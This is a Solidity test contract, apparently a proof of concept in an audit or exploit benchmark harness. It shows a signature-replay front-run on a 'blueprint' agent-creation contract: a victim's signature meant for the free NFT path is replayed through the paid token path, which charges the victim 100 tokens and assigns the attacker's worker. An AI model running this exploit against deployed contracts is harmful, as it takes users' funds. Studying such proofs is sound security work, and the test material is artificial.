// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_225_L00_r2 is ExhibitHarness {
    MockERC721 nft;

    function _setup() private {
        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);
        _impact("cond_front_run", 1);
        _impact("victim_loss_amount", 100e18);
        _impact("attacker_worker_assigned", 1);

        _setup();

        uint256 pk = 0xA11CE;
        address victim = vm.addr(pk);
        address attacker = makeAddr("attacker");
        address attackerWorker = makeAddr("attackerWorker");
        address feeWallet = 0x7D8be0Dd8915E3511fFDDABDD631812be824f578;

        // victim normal setup: funds, approval for protocol payments, owns NFT tokenId 1
        mockToken.mint(victim, 1000e18);
        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        nft.mint(victim, 1);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _measureToken(address(mockToken));

        // victim signs digest only covering (projectId, base64Proposal, serverURL),
        // intending the FREE NFT path createAgentWithSigWithNFT
        string memory proposal = "prop";
        string memory url = "https://app.crestal.network";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // attacker front-runs: replays signature via the PAID token path with
        // substituted tokenAddress and its own privateWorkerAddress
        vm.prank(attacker);
        bytes32 reqId = blueprint.createAgentWithTokenWithSig(
            projectId, proposal, attackerWorker, url, address(mockToken), sig
        );

        // harmful outcome: victim charged 100e18 despite intending free NFT creation,
        // and deployment assigned to attacker's worker
        assertEq(mockToken.balanceOf(victim), 900e18, "victim not charged");
        assertEq(mockToken.balanceOf(feeWallet), 100e18, "fees not taken");
        (, address w) = blueprint.requestDeploymentStatus(reqId);
        assertEq(w, attackerWorker, "not attacker worker");
    }
}

